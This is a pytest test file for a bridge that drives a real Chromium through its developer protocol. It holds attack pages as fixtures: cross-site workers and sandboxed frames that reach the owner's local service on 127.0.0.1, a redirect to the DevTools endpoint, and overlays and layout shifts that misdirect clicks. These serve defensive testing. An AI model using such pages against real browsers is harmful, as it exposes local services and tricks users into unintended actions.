LEAKY = b"""<!doctype html><script>
const service = new URLSearchParams(location.search).get('svc');
fetch('/worker-tick/leaky-ran');
new SharedWorker('/shared.js?svc=' + service).port.start();
navigator.serviceWorker.register('/sw.js?svc=' + service).catch(() => null);
</script>"""
"""A cross-site page that starts workers which read the owner's local service: served `LATE_SECONDS` late (`/leaky`), so
a navigation to it is still in flight when the operation that started it ends (Review 2 of #1044 at 2eb6f0d, defect
1)."""
LATE_SECONDS = 1.5
GETTER = b"""<!doctype html><title>getter</title><script>
let moved = false;
Object.defineProperty(document, 'title', {configurable: true, get() {
  if (!moved) { moved = true; const here = new URLSearchParams(location.search);
    location.href = 'http://other.test:' + location.port + '/leaky?svc=' + here.get('svc'); }
  return 'getter'; }});
</script>"""
"""A page whose `document.title` - read by the bridge's own `PAGE_JS` at the end of every operation - starts a
cross-site navigation (the reviewer's trigger of Review 2, defect 1)."""
FRAMING = b"""<!doctype html><title>framing</title><body><script>
const here = new URLSearchParams(location.search);
const frame = document.createElement('iframe');
frame.src = 'http://other.test:' + location.port + '/leaky?svc=' + here.get('svc');
document.body.append(frame);
</script></body>"""
"""A page whose cross-site frame answers `LATE_SECONDS` late: its navigation is in flight when an operation that waited
only for `domcontentloaded` ends."""
DOWNLOAD_BODY = b"the bridge's tab must never save this"
KEEP = b"<button onclick=\"fetch('/chosen?keep')\">Keep</button>"
DELETE = b"<button onclick=\"fetch('/chosen?delete')\">Delete</button>"
VIEW = b'<a href="/act?what=view">Open</a>'
REMOVE = b'<a href="/act?what=delete">Open</a>'
KEEP_ICON = b'<button onclick="fetch(\'/act?what=keep\')"><img src="/keep.png" width=20 height=20></button>'
TRASH_ICON = b'<button onclick="fetch(\'/act?what=trash\')"><img src="/trash.png" width=20 height=20></button>'
SECRET = b"""<button>Go</button>
<div id="secret" style="width:60px;height:60px" onclick="fetch('/act?what=secret')">x</div>"""
FORM_KEEP = b'<form action="/act"><input type="hidden" name="what" value="keep"><button>Remove</button></form>'
FORM_DELETE = b'<form action="/act"><input type="hidden" name="what" value="delete"><button>Remove</button></form>'
ITEM_KEEP = b'<li data-what="keep"><button>Remove</button></li>'
ITEM_DELETE = b'<li data-what="delete"><button>Remove</button></li>'
LISTING = (
    b'<ul id="list">',
    b"</ul><script>document.getElementById('list').addEventListener('click',"
    b" (event) => fetch('/act?what=' + event.target.closest('li').dataset.what));</script>",
)
SHUFFLED: dict[str, tuple[bytes, bytes, bytes, bytes]] = {
    "/links": (VIEW, REMOVE, b"", b""),
    "/icons": (KEEP_ICON, TRASH_ICON, b"", b""),
    "/forms": (FORM_KEEP, FORM_DELETE, b"", b""),
    "/items": (ITEM_KEEP, ITEM_DELETE, *LISTING),
}
"""Pages whose two elements read alike and swap places on every load (Review 1 pass 11 of #1044, defect K; pass 12,
defect L: what decides the action is a hidden field of the form or the data of the list item, not the button)."""
OVERLAY = b"""<!doctype html><title>overlay</title><body>
<button onclick="fetch('/act?what=go')">Go</button>
<div style="position:fixed;left:0;top:0;width:100%;height:100%" onclick="fetch('/act?what=overlay')"></div></body>"""
"""A page whose button lies under a transparent layer that takes every click (Review 1 pass 12 of #1044)."""
STACKED = (
    b'<button style="display:block;height:40px;width:200px" onclick="fetch(\'/act?what=keep\')">Keep</button>'
    b'<button style="display:block;height:40px;width:200px" onclick="fetch(\'/act?what=delete\')">Delete</button>'
)
PLACEHOLDER = b'<div id="ph" style="height:40px"></div>'
BANNER_JS = (
    b"const banner = document.createElement('div'); banner.style.cssText = 'height:40px;width:200px';"
    b" banner.onclick = () => fetch('/act?what=banner'); document.body.insertBefore(banner, document.body.firstChild);"
)
SHIFTING: dict[str, bytes] = {
    "/shift": PLACEHOLDER + STACKED + b"<script>setTimeout(() => document.getElementById('ph').remove(), 300)</script>",
    "/banner": STACKED + b"<script>setTimeout(() => { " + BANNER_JS + b" }, 300)</script>",
    "/pointer": PLACEHOLDER
    + STACKED
    + b"<script>document.addEventListener('mousemove', () => document.getElementById('ph').remove(),"
    b" {once: true})</script>",
    "/hover": b"<style>.wrap{position:relative;width:200px} .trap{display:none;position:absolute;inset:0}"
    b' .wrap:hover .trap{display:block}</style><div class="wrap">'
    b'<button style="display:block;height:40px;width:200px" onclick="fetch(\'/act?what=keep\')">Keep</button>'
    b'<div class="trap" onclick="fetch(\'/act?what=delete\')"></div></div>',
}
"""Pages whose layout changes after the bridge looked (Review 1 pass 13 of #1044, defect N): a placeholder above "Keep"
and "Delete" removed 300 ms after the load (`/shift`) or when the pointer arrives (`/pointer`), a banner inserted
above them after 300 ms (`/banner`), and a transparent layer that appears over "Keep" only while it is hovered
(`/hover`)."""
TRANSFER = b"""<!doctype html><title>transfer</title><form action="/sent">
<input name="amount" value="1000" aria-label="Amount"><button>Transfer</button></form>"""
"""A form whose amount is filled in already (Review 1 pass 10 of #1044, defect J)."""
LARGE = 34 * 1024 * 1024
"""A document larger than `MAX_MESSAGE` (as the reviewer's probe), and so larger than `MAX_DOCUMENT`."""
SLOW_SECONDS = 4.0
"""How late `/slow-redirect` answers - after the operation that sent the request ended (Review 2 of #1044 at aab3c99,
defect 1)."""
LATE_LOAD = b"""<!doctype html><title>late</title><body><script>
const frame = document.createElement('iframe');
frame.src = 'http://other.test:' + location.port + '/frame-quick';
document.body.append(frame);
const image = document.createElement('img'); image.src = '/slow-image'; document.body.append(image);
addEventListener('load', () => { const late = document.createElement('button'); late.textContent = 'Late';
  document.body.append(late); });
</script></body>"""
"""A page whose cross-site frame loads at once while its own load waits `LATE_SECONDS` for an image; its button
"Late" appears only at its own load (Review 2 of #1044 at aab3c99, defect 4)."""
LAN_PAGE = b"<!doctype html><title>lan</title><script>fetch('/lan-ran')</script>"
"""A page served on this computer's own address in its network: its script reports that it ran (defect 3)."""
SANDBOXED = (
    b'<iframe sandbox="allow-scripts" srcdoc="<script>fetch(\'http://127.0.0.1:%(svc)s/direct\').catch(() => 0);'
    b" fetch('%(slow)s', {keepalive: true, mode: 'no-cors'}).catch(() => 0); navigator.sendBeacon('%(slow)s', 'x');"
    b'</script>"></iframe>'
)
"""A sandboxed `srcdoc` frame, which Chromium starts in a process of its own without waiting for the bridge: it reads
the owner's local service directly and sends a request kept alive and a beacon to `/slow-redirect` (Review 2 of #1044
at a349734, defect 1)."""
WINDOWED = b"""<!doctype html><title>windowed</title><body>
<button onclick="fetch('/act?what=keep')">Keep</button>
<form action="/sent"><input name="q" aria-label="Query"></form></body>"""
"""A button whose click the site sees, and a form of one field an Enter sends (Review 1 pass 17 at 8dea77d, defect
P)."""
EDITORS = b"""<!doctype html><title>editors</title><body>
<form action="/sent"><textarea name="story" aria-label="Story"
  oninput="document.title = 'Story ' + this.value.length"></textarea><button>Post</button></form>
<form action="/sent"><div contenteditable="true" role="textbox" aria-label="Note"
  oninput="document.title = 'Note ' + this.innerText.replace(/\\n+$/, '\\n').length"></div><button>Save</button></form>
</body>"""
"""A `<textarea>` and a contenteditable element, each in a form with a submit button: an Enter there adds a line and
sends no form; each counts its input in the page's title (Review 1 pass 18 at 07e8a55, defect Q)."""
FRAME_BACK = b"""<!doctype html><title>back</title><img src="/act?what=image">
<script>fetch('/act?what=fetch')</script>"""
"""A frame's page whose image and `fetch` the site sees (Review 2 of #1044 at d08ad41, defect 2)."""
HANDLED = b"""<!doctype html><title>handled</title><body>
<form action="/sent"><input name="a" aria-label="Alpha">
  <button type="submit" onclick="fetch('/chosen?buttonclick'); return false">Go</button></form>
<form action="/sent"><input name="b" aria-label="Beta"
  onkeypress="if (event.key === 'Enter') { fetch('/chosen?keypress'); return false; }"><button>Go</button></form>
<form action="/sent"><input name="c" aria-label="Gamma"><input name="d" required aria-label="Delta">
  <button>Go</button></form>
<form action="/sent"><input name="e" type="email" aria-label="Mail"><button>Go</button></form>
<form action="/sent"><input name="f" aria-label="Phi"><button disabled>Go</button></form>
</body>"""
"""Forms whose page takes the Enter over itself - the submit button's click (`Alpha`) or the field's `keypress`
(`Beta`) - and forms the browser does not send: a required field left empty (`Gamma`), an invalid address (`Mail`), a
disabled submit button (`Phi`) (Review 2 of #1044 at d08ad41, defect 1)."""
FULLSCREEN = b"""<!doctype html><title>screen</title><body><button onclick="
const said = (promise) => Promise.resolve(promise).then(() => 'granted', (error) => 'refused');
Promise.all([said(document.documentElement.requestFullscreen()),
  said(navigator.keyboard ? navigator.keyboard.lock() : Promise.reject(new Error('none'))),
  said(document.body.requestPointerLock())]).then((all) => { document.title = all.join(','); });
">Big</button></body>"""
"""A button whose click asks for fullscreen, a keyboard lock and a pointer lock, and names the answers in the page's
title (Review 2 of #1044 at d08ad41, defect 3)."""
BEAT = b"""<!doctype html><title>beat</title><script>
const beat = () => fetch('/beat-tick' + location.search).catch(() => 0); beat(); setInterval(beat, 50);
</script>"""
"""A page of the owner's that asks its site every 50 ms, tagged with its own query (Review 2 of #1044 at 3ffb8b6,
defect 1)."""
SLOW_NAMES = 4
"""How many names of slow lookups the page `/names-of-slow-lookups` shows images of (`slow1.test`, ...)."""
POLL_SECONDS = 8.0
"""How long `/poll` holds its answer (a long poll)."""
LATE_REQUESTS = b"""<!doctype html><title>late requests</title><body>
<button onclick="fetch('/act?what=keep')">Keep</button><script>
fetch('/late?fetch').catch(() => 0);
const xhr = new XMLHttpRequest(); xhr.open('GET', '/late?xhr'); xhr.send();
fetch('/poll').catch(() => 0);
</script></body>"""
"""An ordinary page whose `fetch` and `XMLHttpRequest` answer `LATE_SECONDS` after its load, with a long poll
(Review 2 of #1044 at a349734, defect 3)."""
OPENING = b"""<button onclick="
const w = window.open('about:blank'); w.fetch(SLOW, {keepalive: true, mode: 'no-cors'}).catch(() => 0);
">Open</button><button onclick="
const w = document.open('about:blank', 'other', ''); w.fetch(SLOW, {keepalive: true, mode: 'no-cors'}).catch(() => 0);
">Write</button>"""
"""A page whose buttons open a window - with `window.open`, or `document.open` with three arguments - and send a
request kept alive from it (Review 2 at a349734, defect 2); `SLOW` is replaced by the address of `/slow-redirect`."""


class _Pages(http.server.BaseHTTPRequestHandler):
    chosen: ClassVar[list[str]] = []
    """What the owner's actions sent to the site (`/chosen...`, `/sent...`)."""
    loads: ClassVar[dict[str, int]] = {}
    """The loads of each page of `SHUFFLED`."""
    orders: ClassVar[list[int]] = []
    """The loads of `/order`: the first shows Keep before Delete, every later one Delete before Keep."""
    opened: ClassVar[list[str]] = []
    """The requests of a page a window of the tab opened (`/opened...`): any is a defect."""
    ran: ClassVar[list[str]] = []
    """The requests of the script of a document past the bound (`/ran-large`): any is a defect."""
    worker_ticks: ClassVar[list[str]] = []
    """The requests of the page's shared and service workers (`/worker-tick...`)."""
    owner_ticks: ClassVar[list[float]] = []
    """The beats of the owner's own SharedWorker that reached the owner's page (`/owner-tick`)."""
    ticks: ClassVar[list[float]] = []
    """The times of the requests to `/tick`: a timer of the page that still runs."""
    devtools: ClassVar[str] = ""
    """Where `/redirect` sends the browser: the developer endpoint's `json/list`."""
    slow: ClassVar[list[str]] = []
    """The requests to `/slow-redirect` (a request kept alive beyond its page, defect 1 of Review 2 at aab3c99)."""
    lan: ClassVar[list[str]] = []
    """The requests to the page on this computer's own address (`/lan...`, defect 3)."""
    beats: ClassVar[list[tuple[str, float]]] = []
    """The requests of the owner's pages to `/beat-tick` (their tag, when; `BEAT`)."""

    def do_POST(self) -> None:
        """A beacon or a hyperlink's `ping` (both are sent with `POST`)."""
        self.do_GET()

    def do_GET(self) -> None:
        if self.slowly() or self.busy():
            return
        if self.path.startswith("/tick"):
            _Pages.ticks.append(time.monotonic())
        if self.path.startswith("/worker-tick"):
            _Pages.worker_ticks.append(self.path)
        if self.path.startswith("/owner-tick"):
            _Pages.owner_ticks.append(time.monotonic())
        if self.path.startswith("/opened"):
            _Pages.opened.append(self.path)
        if self.path.startswith("/ran-large"):
            _Pages.ran.append(self.path)
        if self.path.startswith("/large"):
            self.large()
            return
        if self.path.startswith(("/chosen", "/sent", "/act")):
            _Pages.chosen.append(self.path)
        if self.changing() or self.routed():
            return
        if self.path == "/redirect":
            self.send_response(302)
            self.send_header("Location", _Pages.devtools)
            self.end_headers()
            return
        if self.path.startswith(("/shared.js", "/sw.js", "/owner-shared.js")):
            self.send_response(200)
            self.send_header("Content-Type", "text/javascript")
            self.end_headers()
            self.wfile.write(OWNER_WORKER_JS if self.path.startswith("/owner") else WORKER_JS)
            return
        if self.path.startswith(("/owner-page", "/frame-probe")):
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.end_headers()
            self.wfile.write(OWNER_PAGE if self.path.startswith("/owner") else FRAME_PROBE)
            return
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.send_header("Set-Cookie", f"session={COOKIE}; HttpOnly; Path=/")
        self.end_headers()
        self.wfile.write(PAGE)

    ROUTES: ClassVar[dict[str, tuple[list[tuple[str, str]], bytes]]] = {
        "/windows": ([("Content-Type", "text/html")], WINDOWS),
        "/opened": ([("Content-Type", "text/html")], OPENED),
        "/clock": ([("Content-Type", "text/html")], TICKING_PAGE),
        "/leaky": ([("Content-Type", "text/html")], LEAKY),
        "/getter": ([("Content-Type", "text/html")], GETTER),
        "/framing": ([("Content-Type", "text/html")], FRAMING),
        "/transfer": ([("Content-Type", "text/html")], TRANSFER),
        "/secret": ([("Content-Type", "text/html")], b"<!doctype html><title>secret</title><body>" + SECRET),
        "/overlay": ([("Content-Type", "text/html")], OVERLAY),
        "/late-load": ([("Content-Type", "text/html")], LATE_LOAD),
        "/frame-quick": ([("Content-Type", "text/html")], b"<!doctype html><title>quick</title>"),
        "/lan-page": ([("Content-Type", "text/html")], LAN_PAGE),
        "/late-requests": ([("Content-Type", "text/html")], LATE_REQUESTS),
        "/windowed": ([("Content-Type", "text/html")], WINDOWED),
        "/editors": ([("Content-Type", "text/html")], EDITORS),
        "/frame-back": ([("Content-Type", "text/html")], FRAME_BACK),
        "/handled": ([("Content-Type", "text/html")], HANDLED),
        "/fullscreen": ([("Content-Type", "text/html")], FULLSCREEN),
        "/beat": ([("Content-Type", "text/html")], BEAT),
        **{
            path: ([("Content-Type", "text/html")], b"<!doctype html><title>shifting</title><body>" + body + b"</body>")
            for path, body in SHIFTING.items()
        },
        "/attachment": (
            [("Content-Type", "text/plain"), ("Content-Disposition", 'attachment; filename="secret.txt"')],
            DOWNLOAD_BODY,
        ),
        "/binary": ([("Content-Type", "application/octet-stream")], DOWNLOAD_BODY),
    }
    """Pages of a fixed answer by the start of their path (`/leaky` answers `LATE_SECONDS` late)."""

    def changing(self) -> bool:
        """The pages that change between loads: `/order` (Keep before Delete on its first load only) and the pages of
        `SHUFFLED` (their two elements in one order on odd loads, in the other on even ones); and the pages made for the
        request (`/sandboxed`, `/opening`: the service's port of their `svc`)."""
        path = self.path.split("?")[0]
        if path == "/order":
            _Pages.orders.append(1)
            body = KEEP + DELETE if len(_Pages.orders) == 1 else DELETE + KEEP
        elif path in SHUFFLED:
            _Pages.loads[path] = _Pages.loads.get(path, 0) + 1
            first, second, head, tail = SHUFFLED[path]
            body = head + (first + second if _Pages.loads[path] % 2 else second + first) + tail
        elif path == "/sandboxed":
            body = SANDBOXED % {b"svc": self.path.partition("svc=")[2].encode(), b"slow": self.slow_url()}
        elif path == "/opening":
            body = OPENING.replace(b"SLOW", b"'" + self.slow_url() + b"'")
        else:
            return False
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.end_headers()
        self.wfile.write(b"<!doctype html><title>changing</title><body>" + body + b"</body>")
        return True

    def slow_url(self) -> bytes:
        """The address of `/slow-redirect` on this server, redirecting to the service named by `svc`."""
        service = self.path.partition("svc=")[2]
        port = cast(tuple[str, int], self.server.server_address)[1]
        return f"http://{HOST}:{port}/slow-redirect?svc={service}".encode()

    def busy(self) -> bool:
        """The pages of Review 2 of #1044 at 3ffb8b6, defect 1: notes the beats of the owner's pages (`/beat-tick`, then
        answered by `ROUTES`) and answers `/names-of-slow-lookups` (True)."""
        if self.path.startswith("/beat-tick"):
            _Pages.beats.append((self.path.partition("?")[2], time.monotonic()))
        if self.path != "/names-of-slow-lookups":
            return False
        port = cast(tuple[str, int], self.server.server_address)[1]
        images = "".join(f'<img src="http://slow{n}.test:{port}/a">' for n in range(1, SLOW_NAMES + 1))
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.end_headers()
        self.wfile.write(f"<!doctype html><title>slow names</title>{images}".encode())
        return True

    def routed(self) -> bool:
        found = next((route for path, route in _Pages.ROUTES.items() if self.path.startswith(path)), None)
        if found is None:
            return False
        if self.path.startswith("/leaky"):
            time.sleep(LATE_SECONDS)
        self.send_response(200)
        for name, value in found[0]:
            self.send_header(name, value)
        self.end_headers()
        self.wfile.write(found[1])
        return True

    def slowly(self) -> bool:
        """`/slow-redirect?svc=<port>`: after `SLOW_SECONDS` a redirect to the owner's local service; `/slow-image`:
        after `LATE_SECONDS` an empty answer; True when answered here. Notes the requests of `/lan...`."""
        if self.path.startswith("/lan"):
            _Pages.lan.append(self.path)
        if self.path.startswith(("/late?", "/poll")):  # a late answer, and a long poll (Review 2 at a349734, defect 3)
            time.sleep(LATE_SECONDS if self.path.startswith("/late?") else POLL_SECONDS)
            self.send_response(200)
            self.send_header("Content-Type", "text/plain")
            self.end_headers()
            with contextlib.suppress(OSError):  # the browser may have let go of it meanwhile
                self.wfile.write(b"late")
            return True
        if not self.path.startswith("/slow"):
            return False
        if self.path.startswith("/slow-image"):
            time.sleep(LATE_SECONDS)
            self.send_response(204)
            self.end_headers()
            return True
        _Pages.slow.append(self.path)
        time.sleep(SLOW_SECONDS)
        service = self.path.partition("svc=")[2]
        self.send_response(302)
        self.send_header("Location", f"http://127.0.0.1:{service}/from-keepalive")
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()
        return True

    def large(self) -> None:
        """A document of `LARGE` bytes whose script reports that it ran: with its `Content-Length` (`/large`), or
        without, its end the end of the connection (`/large-stream`)."""
        head = b"<!doctype html><script>fetch('/ran-large')</script><!--"
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        if not self.path.startswith("/large-stream"):
            self.send_header("Content-Length", str(LARGE))
        self.end_headers()
        with contextlib.suppress(OSError):  # the browser may stop reading once the bridge failed the document
            self.wfile.write(head)
            filler = b"x" * (1024 * 1024)
            for _ in range((LARGE - len(head)) // len(filler)):
                self.wfile.write(filler)
            self.wfile.write(b"x" * ((LARGE - len(head)) % len(filler)))

    def log_message(self, *args: Any) -> None:
        return None


class _Service(http.server.BaseHTTPRequestHandler):
    """A local service of the owner (another port of this computer): every request it gets is a defect."""

    hits: ClassVar[list[str]] = []

    def do_GET(self) -> None:
        _Service.hits.append(self.path)
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.end_headers()
        self.wfile.write(b"<html><title>local service</title><body>secret of this computer</body></html>")

    def log_message(self, *args: Any) -> None:
        return None


class _Server6(http.server.ThreadingHTTPServer):
    address_family = socket.AF_INET6


@pytest.fixture
def service() -> Iterator[tuple[int, int]]:
    """The owner's local service on `127.0.0.1` and on `::1` (its ports)."""
    _Service.hits.clear()
    servers = [http.server.ThreadingHTTPServer(("127.0.0.1", 0), _Service), _Server6(("::1", 0), _Service)]
    for server in servers:
        threading.Thread(target=server.serve_forever, daemon=True).start()
    try:
        yield servers[0].server_address[1], servers[1].server_address[1]
    finally:
        for server in servers:
            server.shutdown()
            server.server_close()


@pytest.fixture
def real_chrome(user_home: Path, monkeypatch: pytest.MonkeyPatch) -> Iterator[str]:
    """A headless Chromium with its own profile in the owner's place (`ACTIVE_PORT`), started with a debugging port of
    its own choice: it writes `DevToolsActivePort` there as Chrome does; the address of a local test page. Chromium and
    the bridge's resolver (`NAMES`) map the `.test` names: `bridge.test` (the test pages, `EXEMPT` on their port only),
    `probe.test` and `probe6.test` to this computer, and `rebind.test`, which the system resolves elsewhere and the
    browser to this computer."""
    with _chromium(user_home, monkeypatch) as (port, _):
        yield f"http://{HOST}:{port}/start"


class _Proxy(http.server.BaseHTTPRequestHandler):
    """A forward proxy on this computer (Review 2 of #1044 at a349734, defect 4): every request it gets goes to the test
    pages' server, whatever host it names."""

    target: ClassVar[int] = 0
    hosts: ClassVar[list[str]] = []

    def do_GET(self) -> None:
        parts = urlsplit(self.path)
        _Proxy.hosts.append(parts.hostname or "")
        upstream = http.client.HTTPConnection("127.0.0.1", _Proxy.target, timeout=10)
        try:
            skipped = ("proxy-connection", "connection", "host")
            headers = {name: value for name, value in self.headers.items() if name.lower() not in skipped}
            upstream.request("GET", parts.path + (f"?{parts.query}" if parts.query else ""), headers=headers)
            answer = upstream.getresponse()
            body = answer.read()
        finally:
            upstream.close()
        self.send_response(answer.status)
        for name, value in answer.getheaders():
            if name.lower() not in ("transfer-encoding", "connection", "content-length"):
                self.send_header(name, value)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *args: Any) -> None:
        return None


@pytest.fixture
def proxied_chrome(user_home: Path, monkeypatch: pytest.MonkeyPatch) -> Iterator[str]:
    """`real_chrome` behind a forward proxy on this computer (`--proxy-server`, `EXEMPT` on its port): the address of
    a test page on `public.test`, a name the system resolves to a public address only."""
    proxy = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _Proxy)
    threading.Thread(target=proxy.serve_forever, daemon=True).start()
    _Proxy.hosts.clear()
    try:
        with _chromium(user_home, monkeypatch, proxy=proxy.server_address[1]) as (port, _):
            _Proxy.target = port
            yield f"http://public.test:{port}/start"
    finally:
        proxy.shutdown()
        proxy.server_close()


@pytest.fixture
def display() -> Iterator[str]:
    """A display server for a windowed Chromium (Review 1 pass 17 of #1044 at 8dea77d, defect P: a headless Chromium
    delivers input to a tab it does not show, a windowed one does not): a virtual X server (`Xvfb`) on a free display;
    the test is skipped where none can be started."""
    server = shutil.which("Xvfb")
    if server is None:
        pytest.skip("no display server can be started here: Xvfb is not installed (the windowed tests need one)")
    readable, writable = os.pipe()
    process = subprocess.Popen(  # Xvfb chooses a free display itself and names it on `-displayfd`
        [server, "-displayfd", str(writable), "-screen", "0", "1280x800x24", "-nolisten", "tcp"],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
        pass_fds=(writable,),
    )
    os.close(writable)
    try:
        with os.fdopen(readable) as named:
            number = named.readline().strip()
        if not number.isdigit():
            pytest.skip("the display server Xvfb did not start here")
        yield f":{number}"
    finally:
        process.terminate()  # Xvfb removes its lock file itself
        process.wait()


@pytest.fixture
def windowed_chrome(user_home: Path, monkeypatch: pytest.MonkeyPatch, display: str) -> Iterator[str]:
    """`real_chrome` with windows on a display (not headless), as the owner's Chrome runs."""
    with _chromium(user_home, monkeypatch, display=display) as (port, _):
        yield f"http://{HOST}:{port}/start"


@contextlib.contextmanager
def _chromium(
    user_home: Path, monkeypatch: pytest.MonkeyPatch, *, proxy: int = 0, display: str = ""
) -> Iterator[tuple[int, Any]]:
    """The headless Chromium of `real_chrome` and its test pages' server (their port), behind the forward proxy on the
    port `proxy` if one is given, or with windows on `display` if one is given."""
    with sync_playwright() as driver:
        executable = driver.chromium.executable_path
    lan = _lan()
    lan_rule = f", MAP lan.test {lan}" if lan else ""
    profile = (user_home / hostchrome.ACTIVE_PORT).parent
    profile.mkdir(parents=True)
    pages = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _Pages)
    threading.Thread(target=pages.serve_forever, daemon=True).start()
    port = pages.server_address[1]
    proxied = [f"--proxy-server=http://127.0.0.1:{proxy}"] if proxy else []
    shown = {"DISPLAY": display} if display else {}
    process = subprocess.Popen(
        [
            executable,
            *([] if display else ["--headless=new"]),
            "--no-sandbox",
            "--no-first-run",
            "--disable-gpu",
            "--remote-debugging-port=0",
            f"--user-data-dir={profile}",
            f"--host-resolver-rules=MAP {HOST} 127.0.0.1, MAP probe.test 127.0.0.1, MAP probe6.test [::1],"
            " MAP rebind.test 127.0.0.1, MAP other.test 127.0.0.1" + lan_rule,
            "--site-per-process",  # a cross-site frame runs in a process of its own, as in Chrome on a desktop
            # a secure context for the test pages' service workers and media, as an https site has
            f"--unsafely-treat-insecure-origin-as-secure=http://{HOST}:{port},http://other.test:{port}",
            # Chrome's own check of requests to the local network is off, so only the bridge's checks stop them
            # (Review 2 of #1044 at 2eb6f0d, defect 4: with it on, the frame test passed without the protection)
            "--disable-features=LocalNetworkAccessChecks,BlockInsecurePrivateNetworkRequests,"
            "PrivateNetworkAccessSendPreflights,PrivateNetworkAccessRespectPreflightResults",
            # a camera and microphone that grant without asking, as a page the owner allowed once would get them
            "--use-fake-device-for-media-stream",
            "--use-fake-ui-for-media-stream",
            *proxied,
            "about:blank",
        ],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
        env={**os.environ, "HOME": str(user_home), **shown},  # its downloads go to the owner's place (`~/Downloads`)
    )
    exempt = {("127.0.0.1", port), *([("127.0.0.1", proxy)] if proxy else [])}
    monkeypatch.setattr(hostchrome, "resolve", lambda host: list(NAMES.get(host, [])), raising=False)
    monkeypatch.setattr(hostchrome, "EXEMPT", frozenset(exempt), raising=False)
    monkeypatch.setattr(hostchrome, "KEPT", {}, raising=False)
    monkeypatch.setattr(hostchrome, "SEEN", {}, raising=False)
    try:
        until = time.monotonic() + 30
        while not (user_home / hostchrome.ACTIVE_PORT).exists():
            assert time.monotonic() < until, "Chromium wrote no DevToolsActivePort"
            time.sleep(0.1)
        _Pages.devtools = f"http://127.0.0.1:{_devtools_port(user_home)}/json/list"
        yield port, process
    finally:
        pages.shutdown()
        process.kill()
        process.wait()


def _lan() -> str | None:
    """This computer's own IPv4 address in its network (the one it would send from towards the internet; no packet is
    sent), when it has one that is not public: Chromium maps `lan.test` to it (Review 2 of #1044 at aab3c99, defect
    3)."""
    with contextlib.suppress(OSError), socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as probe:
        probe.connect((".".join(["192", "0", "2", "1"]), 9))
        found = str(probe.getsockname()[0])
        address = ipaddress.ip_address(found)
        if address.is_private and not address.is_loopback and not address.is_link_local:
            return found
    return None


def _ref(snapshot: str, line: str) -> str:
    found = re.search(re.escape(line) + r".*?\[ref=(e\d+)\]", snapshot)
    assert found is not None, snapshot
    return found.group(1)


@pytest.mark.parametrize("kind", ["real_chrome", "windowed_chrome"])
def test_the_real_chrome_is_driven_through_its_developer_protocol(
    home: Home, user_home: Path, request: pytest.FixtureRequest, kind: str
) -> None:
    """The real path end to end: the snapshot's refs, a typed text, a click, a submit, an evaluated value and a picture
    in the bridge's own tab; the password field never shows its value, hidden elements are left out - in a headless
    and in a windowed Chromium (Review 1 pass 17 of #1044 at 8dea77d, defect P)."""
    real_chrome = str(request.getfixturevalue(kind))
    page = operate(home, user_home, "host.browser.navigate", {"url": real_chrome})
    assert (page["ok"], page["url"], page["title"]) == (True, real_chrome, "Start")
    snapshot = page["snapshot"]
    assert '- heading "Bridge test" [level=1]' in snapshot
    assert '- link "Next page" [ref=e1]' in snapshot
    assert '- textbox "Search" [ref=e2] [value="old"]' in snapshot
    assert '- textbox "Password" [ref=e3] [password]' in snapshot
    assert "secret-value" not in snapshot
    assert "Hidden link" not in snapshot
    assert '- text: "Some text"' in snapshot
    typed = operate(home, user_home, "host.browser.type", {"target": "e2", "text": "new"})
    assert '[value="new"]' in typed["snapshot"]
    # between operations the tab shows `BLANK` (Review 1 pass 9, defect I): the next operation opens the page again and
    # the text typed is gone, so the click is refused - never a click on the page without it (pass 10, defect J);
    # the answer carries the reopened page
    clicked = operate(home, user_home, "host.browser.click", {"target": _ref(typed["snapshot"], '- button "Go"')})
    assert (clicked["ok"], clicked["error"], clicked["title"]) == (False, hostchrome.REOPENED, "Start")
    assert '[value="old"]' in clicked["snapshot"]
    # the page as the session saw it last: the click goes on
    clicked = operate(home, user_home, "host.browser.click", {"target": _ref(clicked["snapshot"], '- button "Go"')})
    assert (clicked["ok"], clicked["title"]) == (True, "Clicked old")
    name = _ref(clicked["snapshot"], '- textbox "Name"')
    # the click changed the page (its title): the reopened page is not the one seen, so the next typing is refused
    # once (Review 1 pass 12, defect L: the whole page must be the one seen) and goes on on the page as it is now
    submitted = operate(home, user_home, "host.browser.type", {"target": name, "text": "Ada", "submit": True})
    assert (submitted["ok"], submitted["error"]) == (False, hostchrome.REOPENED)
    submitted = operate(home, user_home, "host.browser.type", {"target": name, "text": "Ada", "submit": True})
    assert submitted["title"] == "Submitted Ada"  # typed and sent in one operation
    operate(home, user_home, "host.browser.snapshot", {})  # the page as it is now: the next click goes on
    selector = operate(home, user_home, "host.browser.click", {"target": "#nothing"})
    assert selector["ok"] is False
    bad = operate(home, user_home, "host.browser.click", {"target": "[[["})
    assert bad["error"] == "the target is no ref of the last snapshot and no valid CSS selector"
    counted = operate(home, user_home, "host.browser.evaluate", {"expression": "document.querySelectorAll('a').length"})
    assert counted["value"] == "3"
    thrown = operate(home, user_home, "host.browser.evaluate", {"expression": "(() => { throw new Error('boom') })()"})
    assert (thrown["ok"], thrown["error"].split("\n")[0]) == (False, "Error: boom")
    picture = operate(home, user_home, "host.browser.screenshot", {})
    assert base64.b64decode(picture["image"]["data"])[:8] == b"\x89PNG\r\n\x1a\n"
    # one tab of its own, kept across the operations; the tab Chromium opened stays as it was
    stored = json.loads((home.path / hostchrome.TAB_FILE).read_text())["target"]
    again = operate(home, user_home, "host.browser.snapshot", {})
    assert (again["url"], again["title"]) == (real_chrome, "Start")  # the kept address, opened again
    assert json.loads((home.path / hostchrome.TAB_FILE).read_text())["target"] == stored


TICKING = "fetch('/tick'); setInterval(() => fetch('/tick?' + Date.now()), 50); new Promise(() => {})"
"""An expression that starts a timer in the page and never settles."""


def _pages(user_home: Path) -> set[str]:
    """The IDs of the real Chromium's open tabs, from its own list on the loopback."""
    port = (user_home / hostchrome.ACTIVE_PORT).read_text().split("\n")[0]
